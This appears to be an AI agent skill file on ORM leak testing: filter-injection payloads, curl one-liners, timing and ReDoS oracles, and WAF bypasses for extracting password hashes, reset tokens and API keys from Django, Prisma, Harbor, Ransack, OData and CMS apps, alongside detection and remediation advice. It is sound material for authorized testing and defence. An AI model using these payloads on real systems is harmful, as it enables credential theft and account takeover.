---
name: godmode-orm-leak
description: "ORM Leak (ORM filter injection) for authorized web and API testing: user-controlled filter field names, relations and operators that let an attacker filter on hidden columns (password hashes, reset tokens, API keys, TOTP secrets) and leak them character by character. Covers Django kwargs lookups and relation traversal, many-to-many loop-backs that bypass preconditions, Prisma operator and type confusion via JSON, extended query strings and j: cookies, Beego/Harbor q= parsing (CVE-2025-30086), Ransack, Entity Framework and OData $filter/$expand, Directus (CVE-2025-64748), Strapi, length, error (MySQL ReDoS), time and collation oracles, and elttam plormber and semgrep-rules. Load when a search, filter, sort or q parameter maps onto ORM lookups. Do not use for raw SQL syntax injection (godmode-sqli) or MongoDB operator injection (godmode-nosql-injection)."
version: "1.0.0"
last_verified: "2026-12-31"
category: web
surface: "Web application / API filter, search and sort features"
severity: high
difficulty: advanced
triggers:
  - "orm leak"
  - "orm injection"
  - "filter injection"
  - "django filter leak"
  - "prisma injection"
  - "ransack"
  - "odata filter"
  - "plormber"
tags:
  - injection
  - orm
  - information-disclosure
  - api
  - web
mitre:
  - T1190
cwe:
  - CWE-943
  - CWE-202
  - CWE-200
owasp:
  - "A01:2021"
  - "A03:2021"
  - "A01:2025"
  - "A05:2025"
  - "API3:2023"
capec:
  - CAPEC-676
tools:
  - burp-suite
  - plormber
  - semgrep
  - codeql
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-sqli
  - godmode-nosql-injection
  - godmode-api-security
  - godmode-graphql
  - godmode-auth-bypass
authorization: required
sources:
  - title: "elttam (Alex Brown) — ORM Leaking More Than You Joined For"
    url: "https://www.elttam.com/blog/leaking-more-than-you-joined-for/"
    date: "2025-12-18"
    kind: research
  - title: "elttam (Alex Brown) — plORMbing your Django ORM"
    url: "https://www.elttam.com/blog/plormbing-your-django-orm/"
    date: "2024-06-23"
    kind: research
  - title: "elttam (Alex Brown) — plORMbing your Prisma ORM with Time-based Attacks"
    url: "https://www.elttam.com/blog/plorming-your-primsa-orm"
    date: "2024-07-08"
    kind: research
  - title: "Positive Security (Lukas Euler) — Ransacking your password reset tokens"
    url: "https://positive.security/blog/ransack-data-exfiltration"
    date: "2023-01-26"
    kind: research
  - title: "PortSwigger — Top 10 web hacking techniques of 2025"
    url: "https://portswigger.net/research/top-10-web-hacking-techniques-of-2025"
    date: "2026-02-05"
    kind: research
  - title: "CVE-2025-30086 — Harbor ORM leak via q parameter"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-30086"
    date: "2025-07-25"
    kind: cve
  - title: "CVE-2025-64748 — Directus concealed fields searchable"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-64748"
    date: "2025-11-13"
    kind: cve
  - title: "CVE-2023-47117 — Label Studio ORM leak in task filters"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2023-47117"
    date: "2023-11-13"
    kind: cve
  - title: "CVE-2023-22894 — Strapi filtering on private fields"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2023-22894"
    date: "2023-04-19"
    kind: cve
  - title: "CVE-2025-64459 — Django _connector SQL injection via dict expansion"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-64459"
    date: "2025-11-05"
    kind: cve
  - title: "elttam — plormber"
    url: "https://github.com/elttam/plormber"
    kind: tool
  - title: "elttam — semgrep-rules"
    url: "https://github.com/elttam/semgrep-rules"
    kind: tool
---

# ORM Leak — Filtering Your Way to Hidden Columns

An ORM leak is not SQL syntax injection. The query is fully parameterized; the attacker controls **which field, relation and operator** the ORM filters on. Filter a list endpoint by `author__user__password__startswith=pbkdf2_sha256$600000$a` and the response tells you, one character at a time, whether the guess matched. Search, filter, sort and `q=` features in admin panels, CMSs and internal APIs are the usual sinks. elttam's research on the class was ranked #2 in PortSwigger's Top 10 web hacking techniques of 2025.

> **Authorization:** Only test within a written, authorized scope. Extraction targets other users' secrets by design: leak a prefix of a value from a test account you own (or a planted canary) and stop. Some relation loops are expensive (elttam saw resource exhaustion with Prisma many-to-many loops); keep request rates low. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Find filter features**: list/search endpoints, `filter[...]`, `where`, `q=`, `$filter`, `search=`, `ordering=`, GraphQL `where:` arguments, admin table filters, CSV/export filters.
2. **Fingerprint the ORM** from parameter shape, errors and stack (table below).
3. **Probe for field control**: filter on a field the UI never offers (`id`, `created_at`, `is_staff`), then a sensitive one (`password`, `reset_token`, `api_key`).
4. **Traverse relations** from the exposed model to `User` or other secret-holding models.
5. **Pick an oracle**: result count/length, error, time, or comparison ordering.
6. **Bypass partial fixes**: alternate relation paths, type confusion, operator aliases, collation.
7. **Prove** with a short prefix of your own secret; report with field allow-list remediation.

---

## Reconnaissance & Surface Mapping

| Parameter shape | Likely stack |
|---|---|
| `?author__username__startswith=a`, `?ordering=-created_at` | Django / DRF (lookup syntax `field__relation__lookup`) |
| `?filter[createdBy][resetToken][startsWith]=a`, JSON `{"where":{...}}` | Prisma (Node), often via Express extended query parser |
| `?q=email=~example.com`, `?q=name=alice` | Beego ORM query DSL (Harbor) |
| `?q[user_reset_password_token_start]=a` | Ransack (Rails / ActiveRecord) |
| `?$filter=startswith(Name,'a')&$expand=CreatedBy` | ASP.NET OData / Entity Framework |
| `?filter[field][_contains]=a`, `?search=a` | Directus |
| `?filters[field][$startsWith]=a` | Strapi |
| `?where[field][like]=a%` | Payload CMS / Sequelize-style middleware |

Ask in black-box mode: does the API echo unknown filter keys silently (ignored) or error? Ransack silently ignores conditions on chains that do not exist, which itself is a schema oracle (Positive Security, 2023-01-26).

---

## Detection & Triage

```text
# 1. baseline: allowed filter
GET /api/articles?title__contains=a              -> 12 results
# 2. unexpected but harmless field
GET /api/articles?id__gt=0                       -> 40 results (field control confirmed)
# 3. relation reach
GET /api/articles?created_by__username__startswith=t   -> results change
# 4. sensitive field
GET /api/articles?created_by__user__password__startswith=p   -> any results?
```

Decision tree:

- Result count changes with a hidden field → ORM leak. Find the cheapest relation path to the secret.
- 400 with "Cannot resolve keyword" (Django) or a validation error listing fields → field names are checked; the error may still enumerate the model (record it).
- Filter accepted but no change → field ignored, or a deny-list is present; try alternate relation paths and type confusion.

---

## Exploitation

### Django (filter kwargs)

Vulnerable pattern: `Model.objects.filter(**request.data)` or `**request.GET.dict()`.

```text
password__startswith=pbkdf2                       # direct (rare)
created_by__user__password__contains=abc          # one-to-one traversal Article -> Author -> User
created_by__departments__employees__user__password__startswith=p   # many-to-many: other users
created_by__user__groups__user__password__startswith=p             # builtin relation loop-back
created_by__user__user_permissions__user__password__startswith=p
```

**Precondition bypass:** with `Article.objects.filter(is_secret=False, **request.data)`, looping back through a many-to-many relation (`categories__articles__...`) makes Django add a second join, so your conditions apply to rows the `is_secret=False` filter was meant to hide (elttam 2024-06-23).

**Error oracle (MySQL):** a ReDoS-shaped `__regex` value exceeds MySQL's default `regexp_time_limit` and the view returns 500 only when the lookahead matches:

```text
created_by__user__password__regex=^(?=^pbkdf2).*.*.*.*.*.*.*.*!!!!$
```

elttam notes this does not carry to SQLite, PostgreSQL or MariaDB defaults. On SQLite, `__startswith` is case-insensitive; `__regex` keeps case.

**Related Django CVEs** (dictionary expansion into QuerySet APIs reaching SQL): CVE-2025-64459 (`_connector` in `filter()/exclude()/get()/Q()`, fixed 5.2.8, 5.1.14, 4.2.26), CVE-2025-57833 (`FilteredRelation` aliases via `annotate()/alias()`, fixed 5.2.6, 5.1.12, 4.2.24), CVE-2024-42005 (JSONField keys in `values()/values_list()`, fixed 5.0.8, 4.2.15). These are SQL injection rather than leaks; check the Django version whenever you see `**kwargs` filters. Label Studio CVE-2023-47117 is a real-world Django ORM leak in task filters.

### Prisma (operator and type confusion)

```text
GET /articles?filter[createdBy][resetToken][startsWith]=06     # relational filter via qs
```

```json
{"resetToken": {"not": "E"}}
```

```text
resetToken[not]=E                          # extended urlencoded parser
Cookie: resetToken=j:{"not": "E"}          # cookie-parser JSON cookie
```

A reset endpoint doing `findFirstOrThrow({where: {resetToken: input}})` accepts `{"not":"E"}` and resets the first user whose token is not `E`; `contains` picks other users (elttam 2025-12-18). When there is no response difference, elttam's time-based technique puts the leak condition first in an `OR` with a large `contains` list so a correct prefix forces extra database work (~400 ms mean difference over 1,000 trials in their lab); `plormber prisma-contains` automates the tournament.

### Beego ORM / Harbor (CVE-2025-30086)

```text
GET /api/v2.0/users?q=email=~elttam.com            # fuzzy match -> email__icontains
GET /api/v2.0/users?q=password=~<prefix>           # leaked hash/salt char by char (pre-fix)
email__password__startswith=...                    # Beego parseExprs overwrite: behaves as password__startswith
```

Harbor 2.13.x before 2.13.1 and 2.12.x before 2.12.4 let administrators leak users' password hash and salt through `q`; elttam documented two bypasses of interim patches before an operator allow-list in v2.14.0, and reported the Beego parsing behavior upstream.

### Ransack (Rails)

```text
GET /posts?q[user_reset_password_token_start]=0
GET /labs?q[creator_roles_name_cont]=superadmin&q[creator_recoveries_key_start]=0
```

Before Ransack 4.0.0 (2023-02-10) all attributes and associations were searchable by default; 4.0.0 requires explicit `ransackable_attributes`/`ransackable_associations`. Old apps pinned below 4.0, or apps that allow-list `*`, remain exposed.

### Entity Framework / OData

```text
GET /odata/Articles?$expand=CreatedBy                               # related entity exposed in EDM
GET /odata/Articles?$filter=startswith(CreatedBy/ApiToken,'a')
GET /odata/Articles?$filter=CreatedBy/ApiToken gt 'a' and CreatedBy/ApiToken lt 'b'   # when functions are disabled
```

`AllowedFunctions = None` blocks `startswith`/`contains` but `gt`/`lt` comparisons still allow binary search; the result order follows the database collation (elttam 2025-12-18). Custom "search all string properties" helpers built with reflection also put password and token columns into `LIKE` clauses.

### CMS and others

- **Directus < 11.13.0 (CVE-2025-64748):** users with read permission could search concealed fields (`token`, `tfa_secret`); values stay masked as `****` but matching records reveal the secret by search.
- **Strapi:** CVE-2023-22894 (filter on private fields such as password hash and reset token, through 4.5.5); CVE-2023-34235 bypassed that fix.
- **Payload CMS < 1.7.0 (CVE-2023-30843)** and **Ghost < 5.46.1 (CVE-2023-31133):** hidden/private fields brute-forced through `where`/`filter`.
- **Sequelize:** operators are JavaScript Symbols, so raw JSON cannot inject them; leaks appear where middleware maps strings like `"like"` or `"gt"` onto `Op.*`.

### Collation and case

MySQL, MariaDB, SQLite and MSSQL default to case-insensitive comparisons. Django and Beego enforce case in application code for some lookups; Prisma and Entity Framework follow the database. For comparison oracles, collation order is not byte order (MSSQL `SQL_Latin1_General_CP1_CI_AS` puts symbols before digits and interleaves case). Recover case afterwards with a case-sensitive operator (`__regex`) or by checking candidate hashes offline.

---

## Current Techniques & Recent CVEs

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2025-12 | Multi-ORM leak class: Beego parsing bypass, Prisma type confusion via qs and `j:` cookies, OData `$expand` + comparison oracle, collation effects | Beego, Prisma, EF/OData, Sequelize middleware, Directus, Strapi | elttam 2025-12-18; PortSwigger Top 10 2025 #2 |
| 2025-11 | CVE-2025-64748 concealed fields searchable | Directus < 11.13.0 | CVE record (CWE-201) |
| 2025-11 | CVE-2025-64459 `_connector` dict expansion → SQLi | Django 4.2 < 4.2.26, 5.1 < 5.1.14, 5.2 < 5.2.8 | Django / CVE record |
| 2025-07 | CVE-2025-30086 `q=password=~` hash leak | Harbor 2.12.x < 2.12.4, 2.13.x < 2.13.1 | CVE record; elttam |
| 2024-07 | Time-based Prisma ORM leak with statistical testing | Prisma + PostgreSQL | elttam 2024-07-08; plormber |
| 2024-06 | Django relation traversal, m2m loop-back precondition bypass, MySQL ReDoS error oracle | Django | elttam 2024-06-23 |
| 2023-02 | Ransack 4.0.0 makes allow-lists mandatory | Rails apps on Ransack < 4.0.0 | Positive Security 2023-01-26 |

---

## WAF / Filter / Defense Bypass

- **Alternate relation paths**: a deny-list on `password` misses `email__password__startswith` (Beego overwrite), `groups__user__password`, or a second m2m path.
- **Type confusion**: send an object where a string is expected (`{"not":"x"}`, `field[not]=x`, `j:{...}` cookie).
- **Operator aliases**: when `startswith`/`contains` are blocked, use `gt`/`lt`/`gte`/`lte`/`in`/`range` with binary search, or `regex`/`iregex`.
- **Prefix-only validation**: validators that check only the first segment of `a__b__c` allow anything after it; validators that check segment count can be beaten by fuzzy-match formats (Harbor bypass 2).
- **Encoding**: `filter%5BcreatedBy%5D%5BresetToken%5D%5BstartsWith%5D=a` when a WAF matches literal brackets.

Request templates and oracle scripts: [arsenal](arsenal.md).

---

## Proving Impact (Safe PoC)

- Create two test accounts. From account A, leak the first 6-8 characters of account B's reset token, API key or password hash prefix (the algorithm/iteration header plus a few salt characters is enough), then stop.
- Show the oracle with a true and false request side by side (result count or status).
- For Prisma auth-bypass variants, reset only your own test account.
- State the full value is recoverable with N requests; do not recover it or crack hashes unless the program explicitly asks.

---

## Detection / Defender View

- **Access logs:** filter parameters naming fields the UI never sends (`password`, `token`, `secret`, `hash`, `salt`, `tfa`), double-underscore chains with three or more segments, `$expand` on user entities, and long runs of requests where only the last character of a `startswith`/`=~` value changes.
- **App logs:** Django `FieldError: Cannot resolve keyword`, OData `ODataException` on disallowed properties, Prisma validation errors on unexpected operators.
- **Database:** slow-query or `pg_stat_statements` entries with `LIKE` on credential columns originating from list endpoints; MySQL `Timeout exceeded in regular expression match` errors.
- **SAST:** elttam `semgrep-rules` (`django-orm-dynamic-lookup-variable-key`, `django-orm-dynamic-orderby-or-values` and rules for Prisma, Beego, EF) and CodeQL flows from request objects into `filter(**...)`, `where`, `$filter`. elttam says the rules are not fully robust; review by hand.

## Remediation

- **Allow-list filterable fields, relations and operators** per endpoint; validate the whole expression, not its prefix or segment count. Map public filter names to internal fields server-side.
- **Never expand request dictionaries into ORM calls** (`filter(**request.GET)`, `where: req.query`), and keep Django patched for CVE-2024-42005, CVE-2025-57833 and CVE-2025-64459.
- **Enforce scalar types** for values before they reach the ORM (reject objects/arrays); use the simple query parser in Express and avoid JSON cookies.
- **Exclude secrets from query models**: OData `IgnoreDataMember` / EDM shaping, DRF `filterset_fields`, Ransack `ransackable_attributes`, Directus/Strapi field permissions that also apply to search and filter, not only to output.
- **Patch**: Harbor ≥ 2.12.4 / 2.13.1 (operator allow-list in 2.14.0), Directus ≥ 11.13.0, Ransack ≥ 4.0.0, Strapi/Payload/Ghost past the CVE fixes above.
- **Store secrets as hashes** (reset tokens, API keys) and compare in constant time, so a leaked value is not directly usable.
- **Rate-limit list/search endpoints** and alert on the access-log patterns above.

## Engagement Cheatsheet

```bash
# 1. field control
curl -s "https://t/api/articles?id__gt=0" | jq length
# 2. relation + sensitive field
curl -s "https://t/api/articles?created_by__user__password__startswith=pbkdf2" | jq length
# 3. Prisma-style
curl -s "https://t/articles?filter[createdBy][resetToken][startsWith]=0" | jq length
# 4. Harbor-style
curl -s -u admin:x "https://t/api/v2.0/users?q=password=~a" | jq length
# 5. OData
curl -s "https://t/odata/Articles?\$expand=CreatedBy&\$filter=CreatedBy/ApiToken%20gt%20'm'" | jq '.value|length'
# 6. time oracle (Prisma): plormber prisma-contains ... (see arsenal.md)
```

## Pitfalls & OPSEC

- Case-insensitive collations make `startswith` lie about case; confirm with a case-sensitive operator before reporting a recovered value.
- Pagination hides matches: filter on a narrow base set (your own article) so "one result vs zero" is the oracle.
- Relation loop-backs multiply joins; Prisma m2m loops caused resource exhaustion in elttam's tests. Use the shortest path.
- Admin-only leaks (Harbor) are still valid findings, but severity depends on the privilege boundary crossed; say which role was needed.
- Caches and CDNs can serve stale list responses; add a cache-buster parameter that the ORM ignores.

## Key References

- CWE-943, CWE-202, CWE-200; CAPEC-676 (closest CAPEC: query-logic injection); OWASP A01:2021/A03:2021, A01:2025/A05:2025, API3:2023; ATT&CK T1190.
- elttam — ORM Leaking More Than You Joined For (2025-12-18) — https://www.elttam.com/blog/leaking-more-than-you-joined-for/
- elttam — plORMbing your Django ORM (2024-06-23) — https://www.elttam.com/blog/plormbing-your-django-orm/
- elttam — plORMbing your Prisma ORM with Time-based Attacks (2024-07-08) — https://www.elttam.com/blog/plorming-your-primsa-orm
- Positive Security — Ransacking your password reset tokens (2023-01-26) — https://positive.security/blog/ransack-data-exfiltration
- PortSwigger — Top 10 web hacking techniques of 2025 — https://portswigger.net/research/top-10-web-hacking-techniques-of-2025
- NVD — CVE-2025-30086, CVE-2025-64748, CVE-2023-47117, CVE-2023-22894, CVE-2025-64459 — https://nvd.nist.gov/vuln/detail/CVE-2025-30086 · https://nvd.nist.gov/vuln/detail/CVE-2025-64748 · https://nvd.nist.gov/vuln/detail/CVE-2023-47117 · https://nvd.nist.gov/vuln/detail/CVE-2023-22894 · https://nvd.nist.gov/vuln/detail/CVE-2025-64459
- Tools — plormber https://github.com/elttam/plormber ; elttam semgrep-rules https://github.com/elttam/semgrep-rules
